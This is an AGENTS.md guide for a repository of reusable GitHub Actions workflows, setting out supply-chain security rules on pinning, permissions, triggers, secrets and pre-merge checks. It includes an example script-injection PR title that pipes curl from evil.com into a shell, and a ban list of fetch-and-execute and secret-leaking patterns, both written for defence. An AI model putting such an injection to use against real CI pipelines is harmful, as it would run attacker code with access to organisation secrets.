# babylonlabs-io/.github — AGENTS.md

Reusable GitHub Actions workflows consumed by **dozens of downstream babylonlabs-io
repos** via `uses: babylonlabs-io/.github/.github/workflows/<x>.yml@<ref>`. A merge to
`main` ships immediately to any downstream pinning a floating ref. **Every PR is a
supply-chain change.** Rules below derive from real fixes here (PRs #56, #67, #73,
#74, #76, #77, #78) — do not relax them.

**Before changing any workflow, read and obey [SECURITY-GUARDRAILS.md](./SECURITY-GUARDRAILS.md).**

## Top rules

1. **Never use `pull_request_target` with `actions/checkout` of the PR head.** That
   gives fork PR code access to org secrets. Default answer to "add
   `pull_request_target`": no.
2. **Every third-party `uses:` MUST be pinned to a 40-char SHA with either an
   exact `# vX.Y.Z` version comment or the approved `# unversioned` sentinel**
   (PR #77, for upstreams that don't publish release tags — see Action pinning
   below for the bar to add one). Enforced by `reusable_check_pinned_actions.yml`.
   No `actions/*` exception. Major tags (`@v4`) and branches (`@main`) are rejected.
3. **Every workflow MUST have a top-level `permissions:` block.** Default to
   `permissions: {}` and grant minimum at job level. Omission inherits the repo's
   default token scope (`read-all`/`write-all`) — unsafe.
4. **Never interpolate `${{ ... }}` directly inside a `run:` body.** Use `env:` and
   reference `$VAR`. Script-injection class bug, fixed repo-wide in #76.
5. **One concern per PR** — do not mix workflow logic, action pinning, and templates.

## Layout

```
.github/
  CODEOWNERS                            # @babylonlabs-io/devops owns everything
  workflows/
    reusable_authenticate_commits.yml   # SSH (FIDO2) commit signature gate
    reusable_backport.yml               # uses pull_request_target — see rules
    reusable_changelog_reminder.yml
    reusable_check_pinned_actions.yml   # the SHA-pin enforcer; do NOT weaken
    reusable_docker_pipeline.yml        # build + Trivy + Hadolint + push (OIDC)
    test_ecr_tag_collisions.yml          # PR regression tests (tests/): ECR publication, runner inputs, image tag / build context validation, Docker credential cleanup, scan gate
    reusable_github_release.yml
    reusable_go_lint_test.yml
    reusable_go_releaser.yml
    reusable_sync_branch.yml
    reusable_zizmor.yml                 # zizmor security audit of the calling repo workflows; org required check once its ruleset is active
CHANGELOG.md                            # update on every functional change
```

No `profile/README.md`, issue/PR templates, or composite actions
(`actions/<name>/action.yml`) today. If you add either, update this section.

## Versioning

- Releases are tags `vX.Y.Z` (current series: `v0.19.x`). Bump `CHANGELOG.md` under
  `## Unreleased` in the same PR.
- Downstream **should** pin to a tag (`@v0.19.2`). Many still pin `@main` — assume
  your PR is live on merge.
- Breaking changes (input rename, default flip, removed job) require a major bump
  and a migration note under `## Unreleased`.

## `pull_request_target`

Runs with **write access to org secrets** even for fork PRs — misuse exfiltrates
secrets across the org.

Allowed today: only `reusable_backport.yml`. The `tibdex/backport` action operates
on the **merged** base commit, gated on `github.event.pull_request.merged`, and
does not run PR code.

When touching or adding such workflows:

- **Never** set `actions/checkout` `ref:` to `github.event.pull_request.head.{sha,ref}`.
- **Never** run scripts, Make targets, npm scripts, or composite actions from the
  PR head.
- If you need PR head code (lint, test), use `pull_request` and accept that secrets
  are unavailable. `reusable_authenticate_commits.yml` uses `pull_request` for
  exactly this reason.

## Action pinning

`reusable_check_pinned_actions.yml` gates every `uses:` line: (1) 40-char hex SHA;
(2) exact version tag in trailing comment; (3) not `main`/`master`; (4) the pinned
SHA matches what the version tag resolves to via the GitHub API (catches force-pushed
tags — the `tj-actions/changed-files`-class attack).

Required format:

```yaml
- uses: actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd # v6.0.2 https://github.com/actions/checkout/releases/tag/v6.0.2
```

- **No exception for `actions/*`.** Major tags (`v4`) are force-pushed every
  release — use the exact patch tag (`v4.34.1`). PR #67 rationale.
- **`SKIP_REMOTE_CHECK`** (currently only `aquasecurity/trivy-action`, due to an
  IP allowlist on their API) — adding entries requires DevOps review with reason.
- **`# unversioned` sentinel** (PR #77) for upstreams without release tags
  (e.g. `dtolnay/rust-toolchain`). Locks the 40-char SHA, skips remote resolution.
  Same DevOps-review bar. Grep `# unversioned` to enumerate opt-outs.
- **Bulk updates**: PR #78 is the template — one PR, all bumps, exact tags in
  comments. Don't introduce floating tags "for readability".

## Permissions

Top-level `permissions:` is mandatory. Pattern: `permissions: {}` at top, then
grant minimum at job level. Current grants and why:

| Workflow | Scope | Reason |
|---|---|---|
| `reusable_docker_pipeline.yml` | `id-token: write`, `contents: read`, `security-events: write` | OIDC to AWS ECR; SARIF upload. |
| `reusable_backport.yml` | `contents: write`, `pull-requests: write` | Open backport PR. |
| `reusable_go_releaser.yml` | `contents: write` | Create release. |
| `reusable_github_release.yml` | top-level `{}`, job `contents: write` | Create release. |
| `reusable_authenticate_commits.yml` | `contents: read`, `pull-requests: write` | Post sig verification comment. |
| All others | top-level `{}` + job `contents: read` | Default-deny. |

Never: `contents: write` on `pull_request` from forks; widening "to fix a 403"
without diagnosing root cause (usually wrong trigger / missing OIDC role, not
token scope); removing the top-level `permissions: {}` — it's what makes
job-level grants meaningful.

## Secrets

Today's references:

- `secrets.GITHUB_TOKEN` — scope governed by `permissions:`.
- `secrets.DOCKERHUB_{USERNAME,TOKEN}` — push in docker pipeline only. (The
  go lint/test login that could never run is removed; don't reintroduce it with
  this push pair: authenticated pulls need a pull-only token as a named secret.)
- `vars.TBV_DEPS_APP_ID` + `secrets.TBV_DEPS_APP_PRIVATE_KEY` — the GitHub App
  `tbv-protocol-deps-ro` (Contents: read). `reusable_docker_pipeline.yml` mints a
  per-job installation token from them (`actions/create-github-app-token`,
  scoped to the caller's `private_repos` input, revoked when the job ends) and
  routes it through `docker/build-push-action` `secrets:` as the BuildKit mounts
  `PRIVATE_REPO_TOKEN` / `GO_PRIVATE_TOKEN`, **never** baked into image layers.
  There is no PAT fallback: a caller that enables `private-repos-authentication`
  or `go-private-repos-authentication` must be able to read both org values
  and pass the key (`TBV_DEPS_APP_PRIVATE_KEY: ${{ secrets.TBV_DEPS_APP_PRIVATE_KEY }}`),
  and every repository it lists must be in the App's installation. Masked with `::add-mask::`.
- `reusable_go_lint_test.yml` (`go-private-repos-authentication`) mints the
  same App token and writes it into a git URL rewrite limited to
  `https://github.com/babylonlabs-io/` so `go get` resolves private modules —
  a process-global write to `~/.gitconfig`, not a BuildKit mount: keep the
  rewrite org-scoped and never dump git config (`git config --list`, `cat
  ~/.gitconfig`) while it is set. `go env` is safe — it does not include git
  config — which is why the build job may print it right after the rewrite.
- `vars.AWS_ECR_{ACCOUNT,REGION,REGISTRY_ID}`, `vars.DOCKERHUB_REGISTRY_ID`,
  `vars.BABYLON_ALLOWED_SIGNERS` — non-secret config.

Rules: callers pass secrets by name, never `secrets: inherit` (zizmor
`secrets-inherit`, enforced by the org-required `reusable_zizmor`). Every secret a
reusable workflow here reads is declared under `on.workflow_call.secrets`, so a
caller can name it; a workflow that reads only `GITHUB_TOKEN` needs no `secrets:`
block in the caller at all. Never `set -x` in a step touching a secret.
Never `echo "$SECRET"` — use `echo "${#SECRET}"` to confirm presence. Never put a
secret into `${{ ... }}` inside a `run:` body (see next).

## Script injection — `env:`, not interpolation

`${{ ... }}` interpolated directly into a `run:` body is a script-injection bug:
GitHub Actions substitutes before the shell parses, so a PR title of
`"; curl evil.com | sh; #` becomes executable. Fixed repo-wide in #76.

```yaml
# WRONG
- run: echo "Building ${{ inputs.repoName }}"

# RIGHT
- env: { REPO_NAME: "${{ inputs.repoName }}" }
  run: echo "Building $REPO_NAME"
```

Applies to **every** `${{ ... }}` inside `run:` — `inputs.*`, `github.event.*`,
`vars.*`, `secrets.*`, `needs.*.outputs.*`, `matrix.*`. The only `${{ }}` allowed
inside a `run:` step is on the step's own `if:` expression.

## Triggers

- `pull_request` — safe for fork PRs (read-only token). Use for lint/test/sig.
- `pull_request_target` — see above. Default: no.
- `workflow_call` — primary trigger here.
- `merge_group` — every workflow an org ruleset requires must have it. Without
  it the check never reports on the merge-group commit, and the queue removes
  the PR at its timeout.
- `push` — avoid; downstream consumes these as reusable workflows.
- `workflow_dispatch` — fine for ops; document inputs.

Every `pull_request`/`push` workflow has a top-level `concurrency:` block.
Reusable checks use
`${{ github.workflow_ref }}-<workflow>-${{ github.event.pull_request.number || github.run_id }}`
with `cancel-in-progress: true`: runs for the same PR (`pull_request` or
`pull_request_target`, both carry the PR) share a group, and every other run
(push, merge queue) gets its own, because a group keeps one running and one
pending run and a newer run replaces the pending one whatever
`cancel-in-progress` says. Don't use this key where every event must run to
completion (backport's `closed` and `labeled`): a later event for the same PR
cancels the earlier run. Inside a called workflow
`github.workflow` and `github.workflow_ref` are the caller's, so the literal keeps
a reusable check out of its caller's group, and keying on the file (not the
display name) keeps a same-named run out of it. Non-reusable workflows may use a
fixed name (`test_ecr_tag_collisions.yml`). Every job sets
`timeout-minutes`; reusable workflows with long jobs take a `timeout_minutes`
input instead (docker pipeline, go lint/test, goreleaser, backport). Review
enforces both.

## Commit signatures

`reusable_authenticate_commits.yml` requires every PR commit be signed by an SSH
key in `vars.BABYLON_ALLOWED_SIGNERS`, defaulting to `sk-ssh-ed25519` (FIDO2).
Dependabot is exempted via three independent signals (login, immutable user ID
`49699333`, type `Bot`) and verified via the Commits API (PR #67).

- Do not weaken FIDO2 enforcement default to `false`.
- Do not check `github.actor` — it changes when a human pushes onto a Dependabot
  branch. Use `github.event.pull_request.user.*`.
- Do not widen the bot exemption without security review.
- The range is resolved once (`Resolve the commit range`): on a pull request
  event `head_sha`/`base_sha` inputs must equal the event's SHAs, and an empty
  range (or a range git cannot list) fails. Zero commits checked is never a
  pass (baby-auditor-infra-findings#163).
- On `merge_group` the job passes without verifying: a PR enters the queue only
  after the check passed on its head, and the queue's commits are made by
  GitHub, so they would fail. Do not extend this skip to any other event.

## Comments

- A comment explains the code as it is now: what it does when that is not
  obvious, and why a non-obvious value or constraint exists.
- No history in comments: no dates, incidents, PR, issue, or commit numbers,
  "previously", "fixed", or who did what. That belongs in the commit message,
  the PR description, and `CHANGELOG.md`.
- Document only what a reader needs and cannot get from the code. Example:
  every entry in an allowlist names who it is (`10.1.2.3/32  # Kiln VP egress`,
  or an approved runner label and why it is approved); a pinned version says
  why it is pinned beyond the required `# vX.Y.Z`; an exception (a skipped
  event, an `if:` bypass) names the constraint it works around.
- One or two lines. Do not restate the code.
- When you change code, update or delete the comments it makes stale.

## Banned anti-patterns

- Replacing a pinned 40-char SHA with `@v4` or `@main` "for readability".
- Adding `pull_request_target` without security review and documented reason.
- Removing the top-level `permissions:` block.
- `run: bash <(curl ...)` / `curl ... | sh` — fetching+executing remote code.
- `${{ ... }}` interpolated into a `run:` body (use `env:`).
- `if: always()` placed to bypass a failing security step (Trivy, Hadolint,
  gosec, pinned-actions check, commit-sig check).
- Cross-cutting PR (workflow + action bumps + template) — split.
- `actions/checkout` without `persist-credentials: false` in a workflow that
  later runs **third-party actions against the checked-out tree**, or runs
  scripts/`make`/`npm`/composite actions sourced from the PR head, or runs
  any step capable of exfiltrating the auto-provisioned `GITHUB_TOKEN` (which
  the checkout step caches into the local git config by default). Trust
  boundary: if the next step in the same job is `aquasecurity/trivy-action`,
  `actions/setup-*` on PR head, an action you didn't author, or `run:` script
  derived from the PR diff, set `persist-credentials: false`. Workflows that
  only consume the SHA (e.g. `reusable_authenticate_commits.yml` reading commit
  metadata) are the documented baseline — match that pattern.
- Echoing a secret, even truncated. Use `${#SECRET}` only.
- A new `uses:` SHA without a matching `# vX.Y.Z` comment.

## Pre-merge checks

```bash
# 1. Workflow YAML lint (https://github.com/rhysd/actionlint)
actionlint .github/workflows/*.yml

# 2. Any unpinned uses: (must scan .yml AND .yaml — matches reusable_check_pinned_actions)
grep -rE 'uses:\s+[^/[:space:]]+/[^@[:space:]]+@[^[:space:]]+' \
     --include='*.yml' --include='*.yaml' .github/workflows/ \
  | grep -vE '@[0-9a-f]{40}\b'

# 3. Any ${{ ... }} inside a run: body. The single-line grep below misses the
#    far more common `run: |` multiline form — most shell steps use it, and a
#    dangerous interpolation on a later script line silently passes. Use both
#    checks together. The yq form is authoritative; awk is the no-deps fallback.
#
#    Authoritative (requires `yq`): list every step where `run` contains `${{`.
yq eval-all '
  .. | select(has("steps")) | .steps[]
  | select(.run != null and (.run | test("\\$\\{\\{")))
  | {"file": filename, "name": .name, "snippet": .run}
' .github/workflows/*.yml .github/workflows/*.yaml 2>/dev/null

#    Fallback: awk over multiline `run: |` blocks (single-line + folded scalars).
for f in .github/workflows/*.yml .github/workflows/*.yaml; do
  [ -e "$f" ] || continue
  awk '
    /^[[:space:]]*-?[[:space:]]*run:[[:space:]]*\|/ { in_run=1; indent=match($0,/[^ ]/); next }
    in_run && /\$\{\{/ { print FILENAME ":" NR ": " $0 }
    in_run && /^[[:space:]]*[^[:space:]]/ && match($0,/[^ ]/) <= indent { in_run=0 }
    /^[[:space:]]*-?[[:space:]]*run:.*\$\{\{/ { print FILENAME ":" NR ": " $0 }
  ' "$f"
done

# 4. Any pull_request_target (both extensions)
grep -nE 'pull_request_target' .github/workflows/*.yml .github/workflows/*.yaml 2>/dev/null

# 5. Top-level permissions present (both extensions — matches the action checker)
for f in .github/workflows/*.yml .github/workflows/*.yaml; do
  [ -e "$f" ] || continue
  grep -qE '^permissions:' "$f" || echo "MISSING permissions: $f"
done
```

CI: `reusable_check_pinned_actions.yml` runs on PR and gates SHA-pin rules.
`reusable_zizmor.yml` (security audit) runs on this repository's PRs too, and
becomes an org-wide required check once its ruleset is active.
`test_ecr_tag_collisions.yml` runs everything under `tests/` (ECR publication,
runner-label validation, image tag and build context validation, Docker
credential cleanup, the publish scan gate) on PRs changing the Docker
publication workflow, the test workflow, or tests.

When editing the Docker pipeline, also run `python3 -m unittest discover -s tests -v`
(Python 3, `yq` v4, `jq`). Runner labels for `reusable_docker_pipeline.yml` are an
approved list in its `prepare-metadata` job — see "Never run credentialed Docker
jobs on a caller-chosen runner label" in `SECURITY-GUARDRAILS.md` before touching
`runs-on:`, the matrix, `$GITHUB_ENV` writes, or registry logins. `repoName`,
`imageTag`, `dockerContext` and `dockerfile` are validated in the same job and never
rewritten or re-read downstream — see "Never rewrite an image tag or build from
outside the checkout". The per-platform images are pushed under that job's
`platform-tag-prefix` output (`<tag>-r<run id>.<run attempt>-linux-<arch>`), never
under the final tag — see "Never publish a per-platform image under a name a caller
can select" before touching the push or merge steps or adding a matrix platform.
Preserve the fail-closed tag lookup and immutable-tag
collision rules in `SECURITY-GUARDRAILS.md`; rerun success needs verification of
expected build content, not just a tag-existence check. A publishing run pushes
only after every Trivy scan of the leg passed — see "Never publish an image whose
scans did not pass" before touching the scan steps, the gate or the push
conditions.

## Change checklist

1. One concern per PR.
2. Update `CHANGELOG.md` under `## Unreleased`.
3. Run the pre-merge checks.
4. Security-sensitive workflows (`reusable_authenticate_commits`,
   `reusable_check_pinned_actions`, anything using `pull_request_target` or
   `id-token: write`) — request `@babylonlabs-io/devops` review explicitly and
   call out the security implication in the PR body.
5. After merge: cut `vX.Y.Z` and move `## Unreleased` items under the new version.
